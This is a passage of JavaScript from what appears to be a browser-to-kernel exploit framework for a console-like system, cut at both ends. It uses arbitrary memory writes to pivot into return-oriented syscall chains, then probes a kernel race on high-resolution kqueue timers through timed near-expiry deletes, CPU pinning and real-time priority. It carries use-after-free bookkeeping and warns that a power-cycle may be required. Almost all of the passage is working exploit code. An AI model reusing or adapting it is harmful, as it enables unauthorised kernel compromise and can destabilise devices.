restoredReadback = verifyAttrs(savedMask, savedPrio);
schedulingRestored = restoredReadback.affinityMatches
&& restoredReadback.priorityMatches;
} catch (e) {
cleanupError = "schedule-restore: "
+ ((e && e.message) ? e.message : String(e));
}
eventConsumed = chainReturned
&& readRc(addRcBuf) === 0 && matchingEvent();
try {
if (!chainAttempted || eventConsumed) {
closeResult = invoke(function () {
return sc(SYS.close, kq).i32;
});
if (!closeResult.returned)
closeState = "ambiguous-do-not-reuse-fd";
else if (closeResult.rc === 0)
closeState = "closed";
else
closeState = "close-returned-error-no-retry";
} else {
holdUnknownKq("expiry-consume-not-proven");
}
} catch (e) {
const m = (e && e.message) ? e.message : String(e);
cleanupError = cleanupError
? cleanupError + "; kq-cleanup: " + m
: "kq-cleanup: " + m;
if (chainAttempted && !eventConsumed)
holdUnknownKq("cleanup-exception");
} finally {
if (chainAttempted && !eventConsumed && !cleanupDeferred)
holdUnknownKq("cleanup-finally-guard");
kq = -1;
}
}
const addRc = readRc(addRcBuf), waitRc = readRc(waitRcBuf);
const cRc = clockRc.map(readRc), times = ts.map(readNs);
const clocksOk = chainReturned
&& cRc.every(function (v) { return v === 0; })
&& times.every(function (v) { return Number.isFinite(v); })
&& times[0] <= times[1] && times[1] <= times[2];
const armBracketNs = clocksOk ? times[1] - times[0] : null;
const waitAfterAddNs = clocksOk ? times[2] - times[1] : null;
const fromBeforeAddNs = clocksOk ? times[2] - times[0] : null;
const postAddOffsetNs = clocksOk
? waitAfterAddNs - DEADLINE_NS : null;
const preAddOffsetNs = clocksOk
? fromBeforeAddNs - DEADLINE_NS : null;
const cleanupVerified = (!chainAttempted || eventConsumed)
&& closeResult && closeResult.returned && closeResult.rc === 0;
let event = null;
try {
event = {
ident: out.dv.getUint32(0, true) >>> 0,
filter: out.dv.getInt16(8, true),
flags: out.dv.getUint16(10, true),
fflags: out.dv.getUint32(12, true) >>> 0,
bytes: bytesHex(out, 32)
};
} catch (_) { event = { error: "unreadable" }; }
if (cleanupDeferred) stage = "cleanup-deferred";
else if (!schedulingRestored) stage = "restore-scheduling";
else if (closeState === "ambiguous-do-not-reuse-fd")
stage = "close-ambiguous";
else if (closeState === "close-returned-error-no-retry")
stage = "close-returned-error";
else if (!stage && (!chainReturned || addRc !== 0 || waitRc !== 1))
stage = "native-chain-result";
else if (!stage && !eventConsumed) stage = "event-mismatch";
else if (!stage && !clocksOk) stage = "clock";
else if (!stage && !cleanupVerified) stage = "cleanup";
return {
proof: "HRT-EXPIRY-CONSUME-A2-CONTROL", firmware: key,
risk: "bounded one-shot expiry/consume; no EV_DELETE or signal",
intentionalSignalSent: false, workerUsed: false,
evDeleteCalled: false, destructiveWorkAttempted: false,
uafAttempted: false, queuedBranchObserved: false,
passed: !stage && chainReturned && addRc === 0
&& waitRc === 1 && eventConsumed && clocksOk
&& schedulingRestored && cleanupVerified,
stage: stage, core: core,
timerDeadlineNs: DEADLINE_NS,
waitTimeoutNs: WAIT_TIMEOUT_NS,
operationError: operationError, cleanupError: cleanupError,
setAffinity: setAffinityResult, setPriority: setPriorityResult,
requestedReadback: requestedReadback,
chainAttempted: chainAttempted, chainReturned: chainReturned,
syscallRc: { clock: cRc, add: addRc, wait: waitRc,
nativeRestoreAffinity: readRc(nativeAffRc),
nativeRestorePriority: readRc(nativePrioRc) },
eventConsumed: eventConsumed, event: event,
timingNs: { armBracket: armBracketNs,
waitAfterAdd: waitAfterAddNs,
fromBeforeAdd: fromBeforeAddNs,
postAddOffsetFromDeadline: postAddOffsetNs,
preAddOffsetFromDeadline: preAddOffsetNs },
saved: { mask: bytesHex(savedMask, 16),
rtprio: bytesHex(savedPrio, 4) },
restoreAffinity: restoreAffinity,
restorePriority: restorePriority,
retryAffinity: retryAffinity,
retryPriority: retryPriority,
restorationVerified: schedulingRestored,
restoredReadback: restoredReadback,
close: closeResult, closeState: closeState,
cleanupVerified: cleanupVerified,
cleanupDeferred: cleanupDeferred,
heldKq: heldKq,
deferredKqCount: hrtDeferredKqs.length
};
};
const HRT_SCHEDULE_PLAN_VERSION
= "a4-same-core-fifo-kill-first-gated-v13";
const HRT_WINDOW_PLAN_VERSION
= "a3-window-js-fifo-v3-timing-only";
const HRT_WINDOW_GATE_TTL_MS = 60000;
let hrtVerifiedWindow = null;
let hrtNearDeleteAttempted = false;
const hrtNearDeleteProof = function (token, count, core) {
const CLOCK_MONOTONIC = 4, EVFILT_HRT = -15;
const EV_ADD = 0x0001, EV_DELETE = 0x0002;
const EV_DISABLE = 0x0008, EV_ONESHOT = 0x0010;
const SIG_SETMASK = 3;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const IDENT = 0x48415233;
const DEADLINE_NS = 400000;
const INLINE_TRIALS = 4, INLINE_TARGET_NS = 398250;
const INLINE_MIN_NS = 395000, INLINE_MAX_NS = 400000;
const INLINE_MEDIAN_MIN_NS = 397000;
const INLINE_MEDIAN_MAX_NS = 399500;
const INLINE_MAX_SPREAD_NS = 5000;
const INLINE_MAX_GAP_NS = 250000;
count = count === undefined ? 720 : (count | 0);
core = core === undefined ? 6 : (core | 0);
const windowProbe = token === "WINDOW-PROBE";
if (token !== "ONE-RISKY-RUN" && !windowProbe)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "acceptance-token-required" };
if (hrtPinnedPhaseUnknown)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "prior-worker-task-unknown",
pageReloadRequired: true };
if (windowProbe) {
hrtVerifiedWindow = null;
hrtVerifiedPhase = null;
hrtVerifiedA4DispatchGuard = null;
}
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "deferred-kqueue-present",
cleanupDeferred: true,
heldKqs: hrtDeferredKqs.slice(0) };
if (!G.POP_R9_RET)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "no-pop-r9" };
if (count < 1 || count > 760 || core < 0 || core >= 128)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "arguments", count: count, core: core };
if (hrtNearDeleteAttempted)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "already-attempted" };
const inlineCalCtx = makeCtx("hrt-a3-inline-cal", 0x8000);
const inlineRiskCtx = makeCtx("hrt-a3-risk", 0x8000);
if (!inlineCalCtx || !inlineRiskCtx)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "inline-context-allocation" };
const fallbackSig = alloc(0x10), savedSig = alloc(0x10);
const fullSig = alloc(0x10);
const expectedSig = alloc(0x10), blockedSig = alloc(0x10);
const checkSig = alloc(0x10), restoredSig = alloc(0x10);
const savedMask = alloc(0x10), oneMask = alloc(0x10);
const checkMask = alloc(0x10), savedPrio = alloc(8);
const workPrio = alloc(8), checkPrio = alloc(8);
const bt = alloc(0x10), addKev = alloc(0x20);
const delKev = alloc(0x20), sink = alloc(8);
const ts = [alloc(0x10), alloc(0x10), alloc(0x10), alloc(0x10)];
const clockRc = [alloc(8), alloc(8), alloc(8), alloc(8)];
const calTs = [alloc(0x10), alloc(0x10)];
const calRc = [alloc(8), alloc(8)];
const inlineSamples = [null, null, null, null];
const gapTs = alloc(0x10);
const addRcBuf = alloc(8), delRcBuf = alloc(8);
const nativeAffRc = alloc(8), nativePrioRc = alloc(8);
const all = [fallbackSig, savedSig, fullSig, expectedSig, blockedSig,
checkSig, restoredSig, savedMask, oneMask, checkMask,
savedPrio, workPrio, checkPrio, bt, addKev, delKev,
sink, gapTs, addRcBuf, delRcBuf, nativeAffRc, nativePrioRc]
.concat(ts).concat(clockRc).concat(calTs).concat(calRc);
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
fullSig.u8.fill(0xff); expectedSig.u8.fill(0xff);
expectedSig.u8[1] &= 0xfe;
expectedSig.u8[2] &= 0xfe;
for (let i = 0; i < clockRc.length; i++)
clockRc[i].dv.setUint32(0, 0x7f7f7f7f, true);
addRcBuf.dv.setUint32(0, 0x7f7f7f7f, true);
delRcBuf.dv.setUint32(0, 0x7f7f7f7f, true);
nativeAffRc.dv.setUint32(0, 0x7f7f7f7f, true);
nativePrioRc.dv.setUint32(0, 0x7f7f7f7f, true);
bt.dv.setUint32(8, 0xeb1c432c, true);
bt.dv.setUint32(12, 0x001a36e2, true);
const makeKevent = function (rec, flags, data) {
rec.dv.setUint32(0, IDENT, true);
rec.dv.setUint32(4, 0, true);
rec.dv.setInt16(8, EVFILT_HRT, true);
rec.dv.setUint16(10, flags, true);
if (data) put(rec.dv, 16, data);
};
makeKevent(addKev, EV_ADD | EV_ONESHOT
| (windowProbe ? EV_DISABLE : 0), bt.addr);
makeKevent(delKev, EV_DELETE, 0);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
let en = 0;
if (rc === -1) {
try { en = getErrno(); } catch (_) { en = -999; }
}
return { returned: true, rc: rc, errno: en };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const bytesEqual = function (a, b, n) {
try {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
} catch (_) { return false; }
};
const bytesHex = function (a, n) {
try {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
} catch (_) { return "<unreadable>"; }
};
const readRc = function (rec) {
try { return rec.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const readNs = function (rec) {
try {
const lo = rec.dv.getUint32(0, true) >>> 0;
const hi = rec.dv.getInt32(4, true);
const ns = rec.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
} catch (_) { return NaN; }
};
const readSignalMask = function (dst) {
return invoke(function () {
dst.u8.fill(0);
return sc(SYS.sigprocmask, 0, 0, dst.addr).i32;
});
};
const setSignalMask = function (src) {
return invoke(function () {
return sc(SYS.sigprocmask, SIG_SETMASK,
src.addr, 0).i32;
});
};
const restoreSignalMaskNow = function (source) {
source = source || savedSig;
let first = setSignalMask(source);
let readback = readSignalMask(restoredSig);
let retry = null;
if (first.rc !== 0 || readback.rc !== 0
|| !bytesEqual(restoredSig, source, 16)) {
retry = setSignalMask(source);
readback = readSignalMask(restoredSig);
}
const restoreCallSucceeded = first.rc === 0
|| (!!retry && retry.rc === 0);
return {
first: first, retry: retry, readback: readback,
verified: restoreCallSucceeded && readback.rc === 0
&& bytesEqual(restoredSig, source, 16),
target: bytesHex(source, 16),
observed: bytesHex(restoredSig, 16)
};
};
const getAffinity = function (dst) {
return invoke(function () {
dst.u8.fill(0);
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
return invoke(function () {
dst.u8.fill(0);
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const verifyAttrs = function (mask, prio) {
const ar = getAffinity(checkMask);
const pr = getPriority(checkPrio);
return {
affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(checkMask, mask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(checkPrio, prio, 4),
mask: bytesHex(checkMask, 16),
rtprio: bytesHex(checkPrio, 4)
};
};
const fallbackRead = readSignalMask(fallbackSig);
if (fallbackRead.rc !== 0)
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "read-signal-mask-before-set",
fallbackRead: fallbackRead };
const signalMaskSet = invoke(function () {
return sc(SYS.sigprocmask, SIG_SETMASK,
fullSig.addr, savedSig.addr).i32;
});
if (signalMaskSet.rc !== 0) {
const mr = restoreSignalMaskNow(fallbackSig);
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "set-signal-mask",
signalMaskSet: signalMaskSet,
fallbackRead: fallbackRead,
maskRestore: mr };
}
const blockedRead = readSignalMask(blockedSig);
const signalMaskBlocked = blockedRead.rc === 0
&& bytesEqual(blockedSig, expectedSig, 16);
if (!signalMaskBlocked) {
const mr = restoreSignalMaskNow();
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "verify-signal-mask",
expected: bytesHex(expectedSig, 16),
observed: bytesHex(blockedSig, 16),
blockedRead: blockedRead, maskRestore: mr };
}
const savedAffinityRead = getAffinity(savedMask);
const savedPriorityRead = getPriority(savedPrio);
if (savedAffinityRead.rc !== 0 || savedPriorityRead.rc !== 0) {
const mr = restoreSignalMaskNow();
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "save-attributes",
affinity: savedAffinityRead,
priority: savedPriorityRead, maskRestore: mr };
}
let anyCore = false;
for (let i = 0; i < 16; i++)
anyCore = anyCore || savedMask.u8[i] !== 0;
const coreAllowed = !!(savedMask.u8[(core / 8) | 0]
& (1 << (core & 7)));
if (!anyCore || !coreAllowed) {
const mr = restoreSignalMaskNow();
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: anyCore ? "core-not-in-saved-mask"
: "empty-affinity",
core: core, savedMask: bytesHex(savedMask, 16),
maskRestore: mr };
}
oneMask.u8[(core / 8) | 0] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workPrio.dv.setUint16(2, RTP, true);
let kq = -1, heldKq = null;
const kqResult = invoke(function () { return sc(SYS.kqueue).i32; });
if (kqResult.rc < 0) {
const mr = restoreSignalMaskNow();
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "kqueue", kqueue: kqResult,
maskRestore: mr };
}
kq = kqResult.rc;
let done = null, calDone = null, buildError = null;
let layoutsPrepared = false;
try {
let cb = chain(inlineCalCtx)
.args([CLOCK_MONOTONIC, calTs[0].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(calRc[0].addr);
for (let i = 0; i < count; i++)
cb = cb.call(stubAddr.get(SYS.getpid)).saveRax(sink.addr);
calDone = cb.args([CLOCK_MONOTONIC, calTs[1].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(calRc[1].addr)
.end();
let b = chain(inlineRiskCtx)
.args([CLOCK_MONOTONIC, ts[0].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[0].addr)
.args([kq, addKev.addr, 1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(addRcBuf.addr)
.args([CLOCK_MONOTONIC, ts[1].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[1].addr);
for (let i = 0; i < count; i++)
b = b.call(stubAddr.get(SYS.getpid)).saveRax(sink.addr);
b = b.args([CLOCK_MONOTONIC, ts[2].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[2].addr)
.args([kq, delKev.addr, 1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(delRcBuf.addr)
.args([CLOCK_MONOTONIC, ts[3].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[3].addr)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, savedMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(nativeAffRc.addr)
.args([RTP_SET, 0, savedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(nativePrioRc.addr);
done = b.end();
layout(inlineCalCtx, calDone.insts, calDone.targetIdx);
layout(inlineRiskCtx, done.insts, done.targetIdx);
layoutsPrepared = true;
} catch (e) {
buildError = (e && e.message) ? e.message : String(e);
}
if (!done || !calDone || !layoutsPrepared) {
const cr = invoke(function () { return sc(SYS.close, kq).i32; });
const mr = restoreSignalMaskNow();
return { proof: "HRT-NEAR-DELETE-A3-RISK", passed: false,
stage: "build-chain", error: buildError,
close: cr, maskRestore: mr };
}
let stage = null, operationError = null, cleanupError = null;
let setAffinityResult = null, setPriorityResult = null;
let requestedReadback = null, maskBeforeFire = null;
let chainAttempted = false, chainReturned = false;
let inlineCalibrationPassed = false;
let inlineReadyToFire = false;
let inlineMinNs = null, inlineMedianNs = null;
let inlineMaxNs = null, inlineSpreadNs = null;
let inlineGapNs = null, gapClock = null;
let recommendedCount = null;
let restoredReadback = null;
let restoreAffinity = null, restorePriority = null;
let retryAffinity = null, retryPriority = null;
let schedulingRestored = false, removed = false;
let closeResult = null, closeState = "open";
let cleanupDeferred = false, maskRestoreDeferred = false;
let signalMaskRestore = null, signalMaskRestored = false;
const holdUnknownKq = function (reason) {
cleanupDeferred = true;
hrtDeferredState = true;
heldKq = kq;
closeState = "held-open-live-state-unknown-" + reason;
try { hrtDeferredKqs.push(kq); }
catch (_) { closeState += "-tracking-failed"; }
};
const triggerPrepared = function (ctx) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, ctx.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
try {
setAffinityResult = setAffinity(oneMask);
if (setAffinityResult.rc !== 0) {
stage = "set-affinity";
} else {
setPriorityResult = setPriority(workPrio);
if (setPriorityResult.rc !== 0) stage = "set-priority";
}
if (!stage) {
requestedReadback = verifyAttrs(oneMask, workPrio);
maskBeforeFire = readSignalMask(checkSig);
const maskStillBlocked = maskBeforeFire.rc === 0
&& bytesEqual(checkSig, expectedSig, 16);
if (!requestedReadback.affinityMatches
|| !requestedReadback.priorityMatches) {
stage = "verify-requested-attributes";
} else if (!maskStillBlocked) {
stage = "signal-mask-changed-before-fire";
} else {
for (let trial = 0; trial < INLINE_TRIALS; trial++) {
calTs[0].u8.fill(0); calTs[1].u8.fill(0);
calRc[0].dv.setUint32(0, 0x7f7f7f7f, true);
calRc[1].dv.setUint32(0, 0x7f7f7f7f, true);
triggerPrepared(inlineCalCtx);
const r0 = readRc(calRc[0]);
const r1 = readRc(calRc[1]);
const a = readNs(calTs[0]);
const z = readNs(calTs[1]);
if (r0 !== 0 || r1 !== 0
|| !Number.isFinite(a)
|| !Number.isFinite(z) || z < a) {
stage = "inline-calibration-clock";
break;
}
inlineSamples[trial] = z - a;
}
if (!stage) {
const a = inlineSamples[1];
const b = inlineSamples[2];
const c = inlineSamples[3];
inlineMinNs = Math.min(a, b, c);
inlineMaxNs = Math.max(a, b, c);
inlineMedianNs = a + b + c
- inlineMinNs - inlineMaxNs;
inlineSpreadNs = inlineMaxNs - inlineMinNs;
recommendedCount = Math.max(1, Math.min(760,
Math.round(count * INLINE_TARGET_NS
/ inlineMedianNs)));
inlineCalibrationPassed = inlineMinNs
>= INLINE_MIN_NS
&& inlineMaxNs <= INLINE_MAX_NS
&& inlineMedianNs >= INLINE_MEDIAN_MIN_NS
&& inlineMedianNs <= INLINE_MEDIAN_MAX_NS
&& inlineSpreadNs <= INLINE_MAX_SPREAD_NS;
if (!inlineCalibrationPassed && !windowProbe) {
stage = "inline-calibration-rejected";
} else {
requestedReadback = verifyAttrs(oneMask, workPrio);
maskBeforeFire = readSignalMask(checkSig);
gapTs.u8.fill(0);
gapClock = invoke(function () {
return sc(SYS.clock_gettime,
CLOCK_MONOTONIC,
gapTs.addr).i32;
});
const calEnd = readNs(calTs[1]);
const gapEnd = readNs(gapTs);
inlineGapNs = gapClock.rc === 0
&& Number.isFinite(calEnd)
&& Number.isFinite(gapEnd)
&& gapEnd >= calEnd
? gapEnd - calEnd : null;
const finalMaskBlocked = maskBeforeFire.rc === 0
&& bytesEqual(checkSig, expectedSig, 16);
if (!requestedReadback.affinityMatches
|| !requestedReadback.priorityMatches) {
stage = "attributes-changed-after-calibration";
} else if (!finalMaskBlocked) {
stage = "signal-mask-changed-after-calibration";
} else if (!windowProbe
&& (inlineGapNs === null
|| inlineGapNs
> INLINE_MAX_GAP_NS)) {
stage = "calibration-gap-too-long";
} else {
inlineReadyToFire = true;
hrtNearDeleteAttempted = true;
chainAttempted = true;
triggerPrepared(inlineRiskCtx);
chainReturned = true;
}
}
}
}
}
} catch (e) {
stage = "operation-exception";
operationError = (e && e.message) ? e.message : String(e);
} finally {
try {
restoreAffinity = setAffinity(savedMask);
restorePriority = setPriority(savedPrio);
restoredReadback = verifyAttrs(savedMask, savedPrio);
if (restoreAffinity.rc !== 0
|| !restoredReadback.affinityMatches)
retryAffinity = setAffinity(savedMask);
if (restorePriority.rc !== 0
|| !restoredReadback.priorityMatches)
retryPriority = setPriority(savedPrio);
if (retryAffinity || retryPriority)
restoredReadback = verifyAttrs(savedMask, savedPrio);
schedulingRestored = restoredReadback.affinityMatches
&& restoredReadback.priorityMatches;
} catch (e) {
cleanupError = "schedule-restore: "
+ ((e && e.message) ? e.message : String(e));
}
removed = !chainAttempted
|| (chainReturned && readRc(delRcBuf) === 0);
try {
if (removed) {
closeResult = invoke(function () {
return sc(SYS.close, kq).i32;
});
if (!closeResult.returned)
closeState = "ambiguous-do-not-reuse-fd";
else if (closeResult.rc === 0)
closeState = "closed";
else
closeState = "close-returned-error-no-retry";
} else {
holdUnknownKq("near-delete-not-proven-removed");
}
} catch (e) {
const m = (e && e.message) ? e.message : String(e);
cleanupError = cleanupError
? cleanupError + "; kq-cleanup: " + m
: "kq-cleanup: " + m;
if (!removed) holdUnknownKq("cleanup-exception");
} finally {
if (!removed && !cleanupDeferred)
holdUnknownKq("cleanup-finally-guard");
kq = -1;
}
if (removed) {
signalMaskRestore = restoreSignalMaskNow();
signalMaskRestored = signalMaskRestore.verified;
} else {
maskRestoreDeferred = true;
}
}
const addRc = readRc(addRcBuf), deleteRc = readRc(delRcBuf);
const cRc = clockRc.map(readRc), times = ts.map(readNs);
const clocksOk = chainReturned
&& cRc.every(function (v) { return v === 0; })
&& times.every(function (v) { return Number.isFinite(v); })
&& times[0] <= times[1] && times[1] <= times[2]
&& times[2] <= times[3];
const armNs = clocksOk ? times[1] - times[0] : null;
const pacedNs = clocksOk ? times[2] - times[1] : null;
const preDeleteFromT0Ns = clocksOk ? times[2] - times[0] : null;
const deleteBracketNs = clocksOk ? times[3] - times[2] : null;
const postDeadlineProven = clocksOk && pacedNs >= DEADLINE_NS;
const nearWindowTiming = postDeadlineProven
&& preDeleteFromT0Ns < 430000;
const slowDeleteObserved = clocksOk && deleteBracketNs >= 50000;
const cleanupVerified = removed && closeResult
&& closeResult.returned && closeResult.rc === 0;
const windowTimingEvidence = chainReturned && addRc === 0
&& deleteRc === 0 && clocksOk
&& postDeadlineProven && nearWindowTiming
&& schedulingRestored && signalMaskRestored
&& cleanupVerified;
const operationPassed = windowTimingEvidence;
if (windowProbe && cleanupVerified && schedulingRestored
&& signalMaskRestored && !cleanupDeferred)
hrtNearDeleteAttempted = false;
if (cleanupDeferred) stage = "cleanup-deferred";
else if (!schedulingRestored) stage = "restore-scheduling";
else if (!signalMaskRestored) stage = "restore-signal-mask";
else if (closeState === "ambiguous-do-not-reuse-fd")
stage = "close-ambiguous";
else if (closeState === "close-returned-error-no-retry")
stage = "close-returned-error";
else if (!stage && (!chainReturned || addRc !== 0 || deleteRc !== 0))
stage = "native-chain-result";
else if (!stage && !clocksOk) stage = "clock";
else if (!stage && !nearWindowTiming)
stage = "post-deadline-window-not-proven";
else if (!stage && !cleanupVerified) stage = "cleanup";
const finalPassed = !stage && windowTimingEvidence;
if (windowProbe && finalPassed)
hrtVerifiedWindow = {
firmware: key, count: count, core: core,
mode: "forced-no-signal-window-probe",
windowPlanVersion: HRT_WINDOW_PLAN_VERSION,
cleanupVerified: true,
schedulingRestored: true,
signalMaskRestored: true,
windowTimingEvidence: windowTimingEvidence,
postDeadlineProven: postDeadlineProven,
nearWindowTiming: nearWindowTiming,
pacedNs: pacedNs,
preAddToDeleteNs: preDeleteFromT0Ns,
deleteBracketNs: deleteBracketNs,
slowDeleteObserved: slowDeleteObserved,
verifiedAtMs: Date.now()
};
return {
proof: "HRT-NEAR-DELETE-A3-RISK", firmware: key,
mode: windowProbe ? "forced-no-signal-window-probe"
: "strict-inline-gated-control",
atomicDisabledOnAdd: windowProbe,
risk: "accepted: unbounded EV_DELETE; power-cycle may be required",
intentionalSignalSent: false, workerUsed: false,
sprayUsed: false, reclaimUsed: false,
destructiveWorkAttempted: chainAttempted,
nearExpiryDetachAttempted: chainAttempted,
uafIntended: false,
passed: finalPassed,
windowGate: windowProbe ? hrtVerifiedWindow : null,
operationPassed: operationPassed,
evidencePassed: windowTimingEvidence,
stage: stage, count: count, core: core,
timerDeadlineNs: DEADLINE_NS,
signalMask: {
fallbackRead: fallbackRead,
set: signalMaskSet, blockedRead: blockedRead,
expectedBlocked: bytesHex(expectedSig, 16),
observedBlocked: bytesHex(blockedSig, 16),
beforeFire: bytesHex(checkSig, 16),
restore: signalMaskRestore,
restoreDeferred: maskRestoreDeferred,
restored: signalMaskRestored
},
operationError: operationError, cleanupError: cleanupError,
inlineCalibration: {
trials: INLINE_TRIALS, samplesNs: inlineSamples,
acceptedMinNs: INLINE_MIN_NS,
acceptedMaxNs: INLINE_MAX_NS,
acceptedMedianMinNs: INLINE_MEDIAN_MIN_NS,
acceptedMedianMaxNs: INLINE_MEDIAN_MAX_NS,
acceptedMaxSpreadNs: INLINE_MAX_SPREAD_NS,
acceptedMaxGapNs: INLINE_MAX_GAP_NS,
warmupNs: inlineSamples[0],
minNs: inlineMinNs, medianNs: inlineMedianNs,
maxNs: inlineMaxNs, spreadNs: inlineSpreadNs,
gapClock: gapClock, gapNs: inlineGapNs,
timingPassed: inlineCalibrationPassed,
readyToFire: inlineReadyToFire,
passed: inlineReadyToFire,
recommendedCount: recommendedCount
},
setAffinity: setAffinityResult, setPriority: setPriorityResult,
requestedReadback: requestedReadback,
chainAttempted: chainAttempted, chainReturned: chainReturned,
syscallRc: { clock: cRc, add: addRc, delete: deleteRc,
nativeRestoreAffinity: readRc(nativeAffRc),
nativeRestorePriority: readRc(nativePrioRc) },
timingNs: { arm: armNs, paced: pacedNs,
preDeleteFromT0: preDeleteFromT0Ns,
deleteBracket: deleteBracketNs },
postDeadlineProven: postDeadlineProven,
nearWindowTiming: nearWindowTiming,
slowDeleteObserved: slowDeleteObserved,
windowTimingEvidence: windowTimingEvidence,
evidenceVerdict: windowTimingEvidence
? "post-deadline window timing and cleanup verified"
: "window timing and cleanup not fully verified",
savedScheduling: { mask: bytesHex(savedMask, 16),
rtprio: bytesHex(savedPrio, 4) },
restoreAffinity: restoreAffinity,
restorePriority: restorePriority,
retryAffinity: retryAffinity,
retryPriority: retryPriority,
restorationVerified: schedulingRestored,
restoredReadback: restoredReadback,
close: closeResult, closeState: closeState,
cleanupVerified: cleanupVerified,
cleanupDeferred: cleanupDeferred,
heldKq: heldKq,
deferredKqCount: hrtDeferredKqs.length,
powerCycleRequired: cleanupDeferred || maskRestoreDeferred
|| !schedulingRestored || !signalMaskRestored
|| !cleanupVerified
};
};
const hrtReachProof = function () {
const EVFILT_HRT = -15, EV_ADD = 0x0001;
const EV_ONESHOT = 0x0010, EINVAL = 22;
const bt = alloc(0x10), kev = alloc(0x20);
const out = alloc(0x20), timeout = alloc(0x10);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const makeKevent = function (ident, flags, data) {
kev.u8.fill(0);
kev.dv.setUint32(0, ident >>> 0, true);
kev.dv.setInt16(8, EVFILT_HRT, true);
kev.dv.setUint16(10, flags >>> 0, true);
if (data) put(kev.dv, 16, data);
};
let kq = -1;
try {
kq = sc(SYS.kqueue).i32;
if (kq < 0)
return { proof: "HRT-REACH-SAFE", passed: false,
stage: "kqueue", rc: kq, errno: getErrno() };
bt.u8.fill(0);
bt.dv.setUint32(8, 0xbac710cb, true);
bt.dv.setUint32(12, 0x00068db8, true);
makeKevent(2, EV_ADD, bt.addr);
const badFlags = sc(SYS.kevent, kq, kev.addr, 1, 0, 0, 0).i32;
const badFlagsErr = badFlags < 0 ? getErrno() : 0;
bt.u8.fill(0);
bt.dv.setUint32(0, 100, true);
makeKevent(3, EV_ADD | EV_ONESHOT, bt.addr);
const badSec = sc(SYS.kevent, kq, kev.addr, 1, 0, 0, 0).i32;
const badSecErr = badSec < 0 ? getErrno() : 0;
bt.u8.fill(0);
bt.dv.setUint32(8, 0x33333333, true);
bt.dv.setUint32(12, 0x33333333, true);
makeKevent(7, EV_ADD | EV_ONESHOT, bt.addr);
const add = sc(SYS.kevent, kq, kev.addr, 1, 0, 0, 0).i32;
const addErr = add < 0 ? getErrno() : 0;
let wait = -2, waitErr = 0, elapsedMs = 0;
let ident = 0, filter = 0;
if (add === 0) {
out.u8.fill(0); timeout.u8.fill(0);
timeout.dv.setUint32(0, 2, true);
const t0 = Date.now();
wait = sc(SYS.kevent, kq, 0, 0, out.addr, 1,
timeout.addr).i32;
elapsedMs = Date.now() - t0;
waitErr = wait < 0 ? getErrno() : 0;
if (wait > 0) {
ident = out.dv.getUint32(0, true) >>> 0;
filter = out.dv.getInt16(8, true);
}
}
const passed = badFlags === -1 && badFlagsErr === EINVAL
&& badSec === -1 && badSecErr === EINVAL
&& add === 0 && wait === 1
&& ident === 7 && filter === EVFILT_HRT;
return {
proof: "HRT-REACH-SAFE", firmware: key,
noSignal: true, evDeleteCalled: false, passed: passed,
badFlags: [badFlags, badFlagsErr],
